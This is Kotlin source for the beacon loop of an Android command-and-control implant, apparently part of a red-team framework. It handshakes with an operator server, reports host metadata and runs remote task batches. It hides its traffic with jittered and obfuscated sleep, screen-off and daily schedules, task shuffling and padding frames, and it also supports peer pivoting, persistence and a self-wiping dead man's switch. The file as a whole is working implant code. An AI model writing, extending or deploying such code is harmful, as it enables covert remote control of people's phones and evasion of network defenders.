package io.umbra.beacon

import java.util.concurrent.atomic.AtomicBoolean
import kotlin.random.Random

/**
 * Beacon loop: handshake, check-in, task execution, jittered sleep.
 *
 * Runs on its own thread; [BeaconService] owns the wake lock and foreground
 * notification so Android does not suspend the loop.
 */
class Beacon(
    private val config: BeaconConfig,
    private val listener: Listener? = null,
) {
    interface Listener {
        fun onLog(message: String)
        fun onStopped()

        /**
         * The loop is alive.
         *
         * Called before every wait of the nap, and once before every cycle.
         * The service renews its wake lock here: a wake lock that is asked
         * for once and never again is a wake lock that outlives a wedged
         * loop, and the loop says it is alive so long as it is running.
         */
        fun onAlive() {}
    }

    private val running = AtomicBoolean(false)
    private val lifecycle = Any()
    private var thread: Thread? = null

    // Owned by the beacon thread; @Volatile so stop() can abort a blocked read.
    @Volatile private var session: Session? = null
    @Volatile private var channel: Channel? = null

    private var sleep = config.sleepSec.toLong()
    private var jitter = config.jitterPercent

    /** When the implant started: the heartbeat carries the uptime. */
    private val startedAt = System.currentTimeMillis()

    /** Sleep obfuscation: an occasional long nap hides the metronome. */
    private var sleepObfuscate = true
    private var failures = 0

    /** The state of the evasion engine: the schedule and the kill switch. */
    private var evasion = Evasion.load(config.stateDir)

    /** Outbound frames of this run: the counter the padding of the shaping counts on. */
    private var framesSent = 0L

    /**
     * The address of the peer listener, once it is bound.
     *
     * It travels in the handshake: the server resolves the chain of a
     * pivot from it.
     */
    @Volatile private var peerAddress: String = ""

    /**
     * The route the server pushed: the transport the phone speaks and the
     * order it may fall back in.
     */
    @Volatile private var route: Route? = null

    /**
     * Start the loop. Refuses if a thread still exists: two live loops would
     * share one session and violate the SEND-SERIAL invariant (frames must
     * leave in nonce order), so a restart waits for [stop] to have joined.
     */
    fun start() {
        synchronized(lifecycle) {
            if (running.get() || thread != null) return
            running.set(true)
            startPeerListener()
            // The pivot callback needs the server address and the agent key.
            TaskRunner.configure(
                TaskRunner.Context(
                    host = config.host,
                    port = config.port,
                    psk = config.psk,
                    agentId = config.agentId,
                    version = config.version,
                    log = { message -> log(message) },
                    stateDir = config.stateDir,
                    android = config.androidContext,
                )
            )
            val t = Thread({ loop() }, "umbra-beacon")
            t.isDaemon = true
            thread = t
            t.start()
        }
    }

    /** Stop the loop, close the transport and wait for the thread to exit. */
    fun stop() {
        val t: Thread?
        synchronized(lifecycle) {
            running.set(false)
            t = thread
            thread = null
            channel?.close()
        }
        // The loop may be asleep: the signal ends the wait at once.
        synchronized(signal) {
            signal.notifyAll()
        }
        if (t != null && t !== Thread.currentThread()) {
            try {
                t.join(STOP_JOIN_MILLIS)
            } catch (_: InterruptedException) {
                // Propagate the interrupt only after the channel is closed.
            }
        }
    }

    fun isRunning(): Boolean = running.get()

    /**
     * The signal that asks the loop to connect again right now.
     *
     * The watchers of the phone use it: a message that arrives at three
     * in the morning does not wait for the end of the sleep.
     */
    private val signal = Object()

    /** Whether somebody asked for an early connect. */
    private var wakeRequested = false

    /**
     * Connect again as soon as possible.
     *
     * The call is safe from any thread: the loop wakes up, does a cycle
     * and goes back to sleep.
     */
    fun wake() {
        synchronized(signal) {
            wakeRequested = true
            signal.notifyAll()
        }
    }

    /**
     * Wait for the interval, or until somebody asks for an early connect.
     *
     * The wait is on a monitor and not on a sleep, so the request of the
     * watcher ends it at once.
     */
    private fun nap(intervalSeconds: Long) {
        val until = System.currentTimeMillis() + intervalSeconds * 1000
        // The nap is waited in slices so that the loop can say it is alive
        // between them.  A single wait of the whole interval would leave the
        // wake lock unrenewed for as long as the operator configured the
        // beacon to sleep -- up to a day.
        while (running.get()) {
            val left = until - System.currentTimeMillis()
            if (left <= 0) break
            // Outside the monitor: renewing the wake lock is a binder call,
            // and stop() takes the same monitor.
            listener?.onAlive()
            // `wakeRequested` is read only under the monitor, as it always was.
            val asked = synchronized(signal) {
                if (wakeRequested || !running.get()) {
                    true
                } else {
                    try {
                        signal.wait(minOf(left, ALIVE_SLICE_MS))
                        false
                    } catch (_: InterruptedException) {
                        return
                    }
                }
            }
            if (asked) break
        }
        synchronized(signal) { wakeRequested = false }
    }

    private fun log(msg: String) {
        listener?.onLog(msg)
        // The notification is what the user of the phone sees; the log is what
        // an operator has after the fact.  Until now the beacon wrote its state
        // nowhere else, so a run that stopped between two notifications left no
        // trace of where it stopped -- the twelfth emulator run is exactly that
        // case.
        android.util.Log.i("umbra", msg)
    }

    private companion object {
        const val STOP_JOIN_MILLIS = 2000L

        /** How long one wait of the nap lasts before the loop says it is alive. */
        const val ALIVE_SLICE_MS = 60_000L

        /** Control frames (REKEY) tolerated before a TASK_BATCH. */
        // One REKEY plus up to four TASK_CANCEL frames may precede the batch.
        const val MAX_CONTROL_FRAMES = 8

    }

    private fun loop() {
        while (running.get()) {
            try {
                // The state of the engine is read again every cycle: the
                // operator may have armed the kill switch since the last
                // check-in.
                evasion = Evasion.load(config.stateDir)
                val reason = Evasion.killSwitch(evasion)
                if (reason != null) {
                    log("the kill switch fired: $reason")
                    running.set(false)
                    break
                }
                // The dead man's switch: the operator stopped checking in,
                // so the implant takes its traces with it and leaves.  An
                // implant that outlives its engagement is an implant
                // nobody watches.
                if (Wipe.deadmanFired(TaskRunner.stateDirPath())) {
                    log("the dead man's switch fired: the operator went quiet")
                    config.androidContext?.let { Wipe.decommission(it, Upk.Null) }
                    running.set(false)
                    break
                }
                listener?.onAlive()
                if (cycle()) {
                    sleep = sleep.coerceIn(1, 86400)
                    val interval = nextIntervalSeconds()
                    log("beacon sleeping ${interval}s")
                    nap(interval)
                }
            } catch (e: InterruptedException) {
                break
            } catch (t: Throwable) {
                failures += 1
                log("cycle failed (${failures}): ${t.message}")
                try {
                    Thread.sleep(backoffSeconds() * 1000)
                } catch (i: InterruptedException) {
                    break
                }
            }
        }
        synchronized(lifecycle) {
            running.set(false)
            thread = null
        }
        listener?.onStopped()
    }

    /** Exponential backoff, capped at 5 doublings (max 5 min). */
    private fun backoffSeconds(): Long = (sleep * (1L shl (failures.coerceAtMost(5)))).coerceAtMost(300)

    /**
     * Sleep interval with jitter and obfuscation.
     *
     * The jitter spreads the check-ins around the configured interval: uniform
     * in [sleep*(1-j), sleep*(1+j)].  The obfuscation adds an occasional long
     * nap on top of it, because a perfectly uniform distribution is a
     * signature of its own.
     */
    private fun nextIntervalSeconds(): Long {
        // The schedule of the day stretches the interval: the phone is busy
        // while the office is open and quiet at night.
        val factor = (Evasion.factor(evasion) * screenFactor()).coerceAtLeast(0.1)
        val base = sleep.toDouble() * factor
        val j = jitter.coerceIn(0, 90) / 100.0
        val lo = (base * (1.0 - j)).coerceAtLeast(1.0)
        val hi = (base * (1.0 + j)).coerceAtLeast(lo)
        var interval = (lo + (hi - lo) * Random.nextDouble()).toLong()
        if (sleepObfuscate && Random.nextDouble() < 0.25) {
            // One check-in in four takes a long nap: 1.5 to 3.5 times the
            // jittered interval.
            interval = (interval * (1.5 + 2.0 * Random.nextDouble())).toLong()
        }
        return interval.coerceAtLeast(1)
    }

    /**
     * The factor the interval gets when nobody is looking at the phone.
     *
     * A phone whose screen is off is a phone that is lying on a table:
     * the check-in stretches, so the traffic of the night is sparse and
     * the battery lasts longer.  The screen of a phone is the closest
     * thing it has to the presence of a person in front of it.
     */
    private fun screenFactor(): Double {
        val ctx = config.androidContext ?: return 1.0
        return try {
            val power = ctx.getSystemService(android.content.Context.POWER_SERVICE)
                as? android.os.PowerManager
            if (power != null && !power.isInteractive) 2.5 else 1.0
        } catch (t: Throwable) {
            1.0
        }
    }

    /** One full beacon cycle. Returns false when the server told us to exit. */
    private fun cycle(): Boolean {
        openChannel()
        handshake()
        return checkin()
    }

    private fun openChannel() {
        channel?.close()
        // The route of the server decides which transport is tried first
        // and which ones come after it.
        val wanted = route?.transports(config.transport.lowercase())
            ?: listOf(config.transport.lowercase())
        var last: Throwable? = null
        for (name in wanted) {
            try {
                channel = when (name) {
                    "http" -> HttpChannel(config.httpBaseUrl, config.httpPath)
                    "tcp" -> TcpChannel(config.host, config.port).also {
                        it.connect()
                        log("tcp connected ${Addr.hostPort(config.host, config.port)}")
                    }
                    else -> {
                        // A transport the phone cannot speak: the route
                        // falls back to the next one.
                        log("the route names the transport $name, which this beacon does not speak")
                        continue
                    }
                }
                return
            } catch (t: Throwable) {
                last = t
            }
        }
        throw last ?: TransportException("no transport could be opened")
    }

    /**
     * The metadata of the handshake: the host facts and where the peer
     * listener waits.
     */
    /** How long the implant has been running, in seconds. */
    private fun uptimeSeconds(): Long = (System.currentTimeMillis() - startedAt) / 1000

    private fun meta(): Upk.MapV {
        // The platform's own reason travels with the beacon's state, because a
        // silent fallback is the one thing this project does not report.
        if (!SysInfo.loaded()) {
            log("native library not loaded: ${SysInfo.nativeError.ifEmpty { "no error was recorded" }}")
        }
        val meta = SysInfo.meta(config.version)
        val address = peerAddress
        if (address.isNotEmpty()) {
            meta.entries["p2p"] = Upk.str(address)
        }
        return meta
    }

    /**
     * Bind the peer listener and serve the pivots that are chained
     * through this host.
     *
     * The listener is bound before the first handshake, so the address is
     * known when the server learns about the beacon.
     */
    private fun startPeerListener() {
        if (config.peerListen.isEmpty()) return
        try {
            peerAddress = Peer.listenPeer(
                config.peerListen, config.psk, config.agentId,
            ) { message -> log(message) }
        } catch (t: Throwable) {
            log("the peer listener could not bind: ${t.message}")
        }
    }

    /**
     * Apply the route the server pushed.
     *
     * The route is the road the beacon has to take: the operator knows the
     * network of the target, the beacon does not.  A transport the phone
     * cannot speak is ignored.
     */
    private fun applyRoute(value: Upk?) {
        if (value == null) return
        val primary = value.field("primary")?.text() ?: ""
        if (primary.isEmpty()) return
        val fallback = (value.field("fallback")?.list() ?: emptyList())
            .mapNotNull { it.text() }
            .filter { it.isNotEmpty() }
        route = Route(
            primary = primary.lowercase(),
            fallback = fallback.map { it.lowercase() },
            front = value.field("front")?.text() ?: "",
            inspect = value.field("inspect")?.flag() ?: false,
        )
        log("the route is now ${route!!.primary} (fallback: ${route!!.fallback.joinToString(", ")})")
    }

    private fun handshake() {
        val suite = Wire.SUITE_AES256_GCM
        val ephemeral = Crypto.x25519Keypair()
        val clientNonce = Crypto.random(16)
        val ts = System.currentTimeMillis() / 1000
        val auth = Crypto.helloAuth(
            config.psk, Crypto.ROLE_AGENT, config.agentId.toByteArray(),
            ephemeral.publicRaw, clientNonce, ts, suite,
        )
        val hello = Upk.map(
            "v" to Upk.num(Wire.HELLO_VERSION.toLong()),
            "role" to Upk.num(Crypto.ROLE_AGENT.toLong()),
            "id" to Upk.str(config.agentId),
            "pub" to Upk.bin(ephemeral.publicRaw),
            "cn" to Upk.bin(clientNonce),
            "ts" to Upk.num(ts),
            "suite" to Upk.num(suite.toLong()),
            "auth" to Upk.bin(auth),
            "meta" to meta(),
            // The capability list is a field of its own in the second
            // version of the handshake: the server reads it before it
            // looks at the metadata and refuses work the phone cannot do.
            "caps" to Upk.Arr(TaskRunner.CAPABILITIES.map { Upk.str(it) }),
            // The version of the implant and the module ABI it speaks.
            "iver" to Upk.str(config.version),
            "abi" to Upk.num(Wire.ABI_VERSION.toLong()),
            // The platform details: the os, the architecture and the family.
            "plat" to Upk.map(
                "os" to Upk.str("android"),
                "arch" to Upk.str(SysInfo.machine()),
                "family" to Upk.str("android"),
            ),
        )
        val boot = Session.fromBootstrap(config.psk, suite, isServer = false)
        val frame = boot.sealValue(Wire.MSG_HELLO, hello)
        val ch = channel ?: throw TransportException("no channel")
        ch.writeFrame(frame)

        val (msgType, ack) = boot.openValue(ch.readFrame())
        if (msgType != Wire.MSG_HELLO_ACK) throw SessionException("expected HELLO_ACK")
        val serverPub = ack.field("pub")?.bytes() ?: throw SessionException("missing server key")
        val serverNonce = ack.field("sn")?.bytes() ?: throw SessionException("missing nonce")
        val sid = ack.field("sid")?.bytes() ?: throw SessionException("missing session id")
        val negSuite = ack.field("suite")?.long()?.toInt() ?: 0
        if (serverPub.size != 32 || serverNonce.size != 16 || sid.size != 16) {
            throw SessionException("malformed HELLO_ACK")
        }
        val want = Crypto.ackAuth(
            config.psk, config.agentId.toByteArray(), ephemeral.publicRaw,
            serverPub, clientNonce, serverNonce, sid, negSuite,
        )
        if (!Crypto.ctEq(want, ack.field("auth")?.bytes())) {
            throw SessionException("server authentication failed (wrong PSK?)")
        }
        val shared = Crypto.x25519Shared(ephemeral.privateKey, serverPub)
        val (prk, km) = Crypto.deriveSession(shared, clientNonce, serverNonce)
        session = Session(negSuite, isServer = false, bootstrap = false, material = km, prk = prk)
        ch.setSessionId(Crypto.hex(sid))

        ack.field("cfg")?.let { cfg ->
            cfg.field("sleep")?.long()?.let { sleep = it.coerceAtLeast(1) }
            cfg.field("jitter")?.long()?.let { jitter = it.toInt() }
            // The server decides whether the check-in pattern is hidden.
            cfg.field("obf")?.flag()?.let { sleepObfuscate = it }
        }
        log("handshake complete (suite=$negSuite)")
        // Every check-in of the operator is a proof that the engagement is
        // alive, so the dead man's switch renews its window.
        Wipe.deadmanRenew(TaskRunner.stateDirPath())
    }

    private fun checkin(): Boolean {
        val sess = session ?: throw SessionException("no session")
        val ch = channel ?: throw TransportException("no channel")
        val ts = System.currentTimeMillis() / 1000
        val checkinFrame = sess.sealValue(Wire.MSG_CHECKIN, Upk.map("ts" to Upk.num(ts), "n" to Upk.num(0)))
        ch.writeFrame(checkinFrame)
        padAfter(ch, sess, checkinFrame.size)

        // The server may rotate keys immediately before the batch. A REKEY
        // frame is sealed with the OLD key set and is always followed by
        // TASK_BATCH, so read until the batch arrives (bounded) instead of
        // guessing a frame count.
        var batch: Upk? = null
        val cancelled = HashSet<String>()
        var rounds = 0
        while (true) {
            rounds += 1
            if (rounds > MAX_CONTROL_FRAMES) throw SessionException("too many control frames")
            val (msgType, body) = sess.openValue(ch.readFrame())
            when (msgType) {
                Wire.MSG_REKEY -> {
                    val seed = body.field("seed")?.bytes()
                    if (seed == null || seed.size != 32) throw SessionException("malformed REKEY seed")
                    sess.applyRekey(seed)
                    log("session rekeyed")
                }
                Wire.MSG_TASK_CANCEL -> {
                    // The operator cancelled a task this beacon already holds.
                    // Remember it and keep reading: the batch that follows says
                    // what to run, and the cancelled ids are skipped there.
                    val id = body.field("id")?.text() ?: ""
                    if (id.isEmpty()) throw SessionException("TASK_CANCEL without a task id")
                    cancelled.add(id)
                    log("task $id cancelled by operator")
                }
                Wire.MSG_TASK_BATCH -> {
                    batch = taskBatch(body)
                    break
                }
                Wire.MSG_KILL -> {
                    log("server sent KILL")
                    bye()
                    return false
                }
                else -> throw SessionException("expected TASK_BATCH, got ${msgType.toInt()}")
            }
        }

        val batchBody = batch ?: throw SessionException("no TASK_BATCH received")
        // Server-side policy wins over the compiled-in cadence.
        val (newSleep, newJitter) = policyFrom(batchBody, sleep, jitter)
        sleep = newSleep
        jitter = newJitter
        batchBody.field("obf")?.flag()?.let { sleepObfuscate = it }
        // The route of the agent travels with the batch: the beacon learns
        // which transport it speaks and in which order it may fall back.
        applyRoute(batchBody.field("route"))
        val tasks = batchBody.field("tasks")?.list() ?: emptyList()
        // The shaping shuffles the batch: a host that always runs the tasks
        // in the order the server sent them has a signature of its own.
        val ordered = if (evasion.shapeReorder && tasks.size > 1) tasks.shuffled() else tasks
        // The heartbeat: the small frame that says "still here, this is
        // what I am".  It is sent after the batch, because a frame that
        // is sent between the check-in and the batch would be sealed with
        // the old keys when the server has already switched.
        ch.writeFrame(
            sess.sealValue(
                Wire.MSG_HEARTBEAT,
                Upk.map(
                    "v" to Upk.num(1),
                    "iver" to Upk.str(config.version),
                    "abi" to Upk.num(Wire.ABI_VERSION.toLong()),
                    "busy" to Upk.num(tasks.size.toLong()),
                    "up" to Upk.num(uptimeSeconds()),
                ),
            )
        )
        for (task in ordered) {
            val id = task.field("id")?.text() ?: ""
            val kind = task.field("kind")?.text() ?: ""
            val args = task.field("args") ?: Upk.map()
            if (id in cancelled) {
                // Still report: the server keeps the cancelled state and stores
                // the output, so the operator can see that nothing ran.
                log("task $id skipped (cancelled)")
                ch.writeFrame(
                    sess.sealValue(
                        Wire.MSG_RESULT,
                        TaskRunner.Outcome(125, ByteArray(0), "cancelled before execution").toValue(id),
                    )
                )
                continue
            }
            log("task $id kind=$kind")
            // The journal of the engagement is a trace of its own, so it
            // is written only while the operator asks for it.
            val stateDir = TaskRunner.stateDirPath()
            if (stateDir.isNotEmpty() && Wipe.journalEnabled(stateDir)) {
                Wipe.journal(stateDir, "task", kind)
            }
            // The marker of the kill switch: the operator sends it and the
            // implant stops existing.
            if (Evasion.markerFired(evasion, args)) {
                ch.writeFrame(
                    sess.sealValue(
                        Wire.MSG_RESULT,
                        TaskRunner.Outcome(0, ByteArray(0), "the kill switch fired").toValue(id),
                    )
                )
                bye()
                running.set(false)
                return false
            }
            when (kind) {
                "exit", "kill", "proc.kill" -> {
                    if (kind == "proc.kill" && !TaskRunner.targetsSelf(args)) {
                        // Another application's process: the platform refuses,
                        // and the refusal is the answer.  The beacon carries on.
                        answer(ch, sess, id, TaskRunner.run(kind, args))
                        continue
                    }
                    // The exit takes the persistence entries with it: the
                    // empty record travels with the result, so the server
                    // does not keep a lie after the engagement.
                    val outcome = TaskRunner.run(kind, args)
                        .with("persist", Upk.Arr(emptyList()))
                        .with("persist_total", Upk.num(0))
                        .with("persist_broken", Upk.num(0))
                    answer(ch, sess, id, outcome)
                    bye()
                    // The exit is the last word of the operator: the
                    // implant takes its persistence entries with it, so the
                    // phone is left the way it was found.  This is also the
                    // path the panic task of the server takes.
                    TaskRunner.removePersistence()
                    running.set(false)
                    return false
                }
                "wipe.self", "decommission" -> {
                    // The end of the engagement: the answer of the wipe
                    // travels first, so the operator reads what was
                    // removed and what was not, and then the implant
                    // leaves the phone.
                    val outcome = TaskRunner.run(kind, args)
                    answer(ch, sess, id, outcome)
                    bye()
                    running.set(false)
                    return false
                }
                "sleep" -> {
                    args.field("sleep")?.long()?.let { sleep = it.coerceIn(1, 86400) }
                    args.field("jitter")?.long()?.let { jitter = it.toInt().coerceIn(0, 90) }
                    answer(ch, sess, id, TaskRunner.run("sleep", args))
                }
                else -> {
                    answer(ch, sess, id, TaskRunner.run(kind, args))
                }
            }
        }
        bye()
        failures = 0
        return true
    }

    /**
     * The answer of a task.
     *
     * A streamed answer travels in pieces: every chunk is a partial
     * result -- the task stays open while the pieces travel -- and the
     * final result closes it.  The answer of a task that does not stream
     * is a single frame, exactly as before.
     */
    private fun answer(ch: Channel, sess: Session, id: String, outcome: TaskRunner.Outcome) {
        for (chunk in outcome.chunks) {
            ch.writeFrame(sess.sealValue(Wire.MSG_RESULT, outcome.partialValue(id, chunk)))
        }
        val last = sess.sealValue(Wire.MSG_RESULT, outcome.toValue(id))
        ch.writeFrame(last)
        padAfter(ch, sess, last.size)
    }

    /**
     * Pad the traffic to the bucket the shaping chose.
     *
     * The padding is a sealed PADDING frame with a random body: the server
     * ignores it, and only the length of the traffic becomes uniform.  The
     * size of the frame depends on the length prefixes of its body, so the
     * body length is solved for instead of guessed -- and the result is
     * checked against the bucket, the way the desktop beacon checks it.
     * One padding frame is sent every `pad_every` frames; zero pads every
     * frame, and a frame that already ends on the bucket needs none.
     */
    private fun padAfter(ch: Channel, sess: Session, frameLen: Int) {
        if (evasion.shapeMode == "off" || evasion.shapeSize <= 0) return
        framesSent += 1
        if (evasion.shapePadEvery > 0 && framesSent % evasion.shapePadEvery != 0L) return
        val bucket = (if (evasion.shapeMode == "random") {
            evasion.shapeSize + Random.nextLong(evasion.shapeSize / 2 + 1)
        } else {
            evasion.shapeSize
        }).toInt()
        if (bucket <= 0 || bucket > (1 shl 20)) return
        val target = ((frameLen + bucket - 1) / bucket) * bucket
        if (target == frameLen) return
        var bodyLen = -1
        outer@ for (prefix in 1..4) {
            for (inner in 1..4) {
                val len = target - frameLen - Wire.HEADER_LEN - Wire.TAG_LEN - 1 - prefix - inner
                if (len < 0) continue
                if (uvarintLen(len.toLong()) == inner &&
                    uvarintLen((len + inner + 1).toLong()) == prefix
                ) {
                    bodyLen = len
                    break@outer
                }
            }
        }
        if (bodyLen < 0) return
        try {
            val frame = sess.seal(Wire.MSG_PADDING, Upk.encode(Upk.bin(Crypto.random(bodyLen))))
            if (frameLen + frame.size != target) {
                log("the padding did not reach the bucket")
            }
            ch.writeFrame(frame)
        } catch (t: Throwable) {
            log("the padding frame could not be sent: ${t.message}")
        }
    }

    /** How many bytes a value needs as an unsigned varint. */
    private fun uvarintLen(value: Long): Int {
        var rest = value
        var count = 1
        while (rest >= 0x80) {
            rest = rest shr 7
            count++
        }
        return count
    }

    private fun bye() {
        try {
            val sess = session
            val ch = channel
            if (sess != null && ch != null) {
                ch.writeFrame(sess.sealValue(Wire.MSG_BYE, Upk.map()))
                ch.flush()
            }
        } catch (_: Throwable) {
        } finally {
            channel?.close()
            session = null
        }
    }
}

/** Build-time configuration, injected by Gradle from the environment. */
data class BeaconConfig(
    val host: String,
    val port: Int,
    val psk: ByteArray,
    val agentId: String,
    val transport: String,
    val httpBaseUrl: String,
    val httpPath: String,
    val sleepSec: Int,
    val jitterPercent: Int,
    val version: String,
    /**
     * The Android context of the implant.
     *
     * The persistence manager needs it: the boot receiver, the sticky
     * service and the alarm are all things the package manager knows
     * about, and only the context can change them.
     */
    val androidContext: android.content.Context? = null,
    /**
     * Where the implant keeps its own state.
     *
     * The persistence entries live there, so the operator can ask the
     * phone what is installed on it long after the fact.
     */
    val stateDir: String = "",
    /**
     * The address of the peer listener ("" = no peer link).
     *
     * The beacon binds it, tells the server where it waits, and serves the
     * pivots that are chained through this host.
     */
    val peerListen: String = "",
)

// ---------------------------------------------------------------------------
// Batch policy
//
// Two rules that a `TASK_BATCH` is read by, kept out of the cycle so they can
// be tested with a document and no session.  They are the same rules as
// `policy_from` and `task_batch` in implant/rust/src/beacon.rs, and
// docs/SCHEMA-CONFORMANCE.md findings 6-9 are why they exist.
// ---------------------------------------------------------------------------

/** The protocol's cadence range (docs/PROTOCOL.md §7.3, `hub.go:1119`). */
internal const val MIN_SLEEP = 1L
internal const val MAX_SLEEP = 86400L
internal const val MAX_JITTER = 90L

/**
 * The cadence a batch asks for, given the one already in force.
 *
 * A value outside the range is **ignored**, not clamped.  The port used to
 * clamp -- `sleep: 0` became a one second beacon, which is the opposite of
 * what a zero means to anyone reading the message -- while Rust applied any
 * value above zero and refused the 25 hour one.  Ignoring a value the
 * protocol does not allow leaves the beacon on the interval the operator
 * last asked for, and both ports now do that.
 */
internal fun policyFrom(batch: Upk, sleep: Long, jitter: Int): Pair<Long, Int> {
    val wantSleep = batch.field("sleep")?.long() ?: sleep
    val newSleep = if (wantSleep in MIN_SLEEP..MAX_SLEEP) wantSleep else sleep
    val wantJitter = batch.field("jitter")?.long() ?: jitter.toLong()
    val newJitter = if (wantJitter in 0L..MAX_JITTER) wantJitter.toInt() else jitter
    return newSleep to newJitter
}

/**
 * The body of a `TASK_BATCH`, which has to be a map.
 *
 * A batch whose body is an array used to be read as a batch with no tasks:
 * every field lookup missed and every default applied, so a broken message
 * became a valid empty one.  The reference (`wire.decode_body`) refuses a
 * non-map body, and so does this.
 */
internal fun taskBatch(body: Upk): Upk.MapV =
    body as? Upk.MapV ?: throw SessionException("TASK_BATCH is not a map")
